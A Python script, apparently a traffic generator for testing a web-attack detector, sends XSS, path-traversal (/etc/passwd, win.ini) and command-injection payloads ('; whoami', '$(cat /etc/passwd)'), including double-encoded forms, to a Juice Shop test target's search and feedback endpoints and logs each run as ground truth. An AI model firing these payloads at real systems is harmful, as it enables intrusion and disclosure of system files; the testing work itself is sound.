"""Hand-crafted XSS / path-traversal / command-injection payloads, plain and double-encoded."""

from __future__ import annotations

import sys
import urllib.parse

import requests
from _safety import target_url
from groundtruth import log_attack, now

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '"><img src=x onerror=alert(1)>',
    "<svg/onload=alert(1)>",
]
TRAVERSAL_PAYLOADS = [
    "../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
]
TRAVERSAL_PRE_ENCODED = (
    "..%2f..%2f..%2fetc%2fpasswd"  # sent as-is: already single-encoded
)
CMDI_PAYLOADS = [
    "; whoami",
    "| id",
    "`uname -a`",
    "$(cat /etc/passwd)",
]


def double_encode(s: str) -> str:
    """URL-encode twice, to test Phase 3's URL normalizer later."""
    return urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")


def send_search(base: str, q: str, tag: str, pre_encoded: bool = False) -> None:
    # Build the query string ourselves: requests' params= would re-encode an
    # already-percent-encoded (double-encoded) payload into a triple-encoded one.
    encoded = q if pre_encoded else urllib.parse.quote(q, safe="")
    r = requests.get(base + "/rest/products/search?q=" + encoded, timeout=15)
    print(f"  [{tag}] search q={q!r} -> {r.status_code}")


def send_feedback(base: str, comment: str, tag: str) -> None:
    # Juice Shop's feedback form is a free-text field a backend might log or process.
    r = requests.post(
        base + "/api/Feedbacks", json={"comment": comment, "rating": 1}, timeout=15
    )
    print(f"  [{tag}] feedback comment={comment!r} -> {r.status_code}")


def main() -> int:
    base = target_url()
    start = now()

    print("[manual_payloads] XSS, in search and feedback")
    for p in XSS_PAYLOADS:
        send_search(base, p, "xss")
        send_feedback(base, p, "xss")

    print("[manual_payloads] path traversal, in search")
    for p in TRAVERSAL_PAYLOADS:
        send_search(base, p, "traversal")
    send_search(base, TRAVERSAL_PRE_ENCODED, "traversal", pre_encoded=True)

    print("[manual_payloads] command injection style, in search")
    for p in CMDI_PAYLOADS:
        send_search(base, p, "cmdi")

    print("[manual_payloads] double-encoded XSS and traversal, in search")
    for p in XSS_PAYLOADS + TRAVERSAL_PAYLOADS:
        send_search(base, double_encode(p), "double-encoded", pre_encoded=True)

    log_attack(
        "manual_payloads",
        "manual_payloads.py",
        start,
        notes="xss, path traversal, command injection, plus double-encoded variants",
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
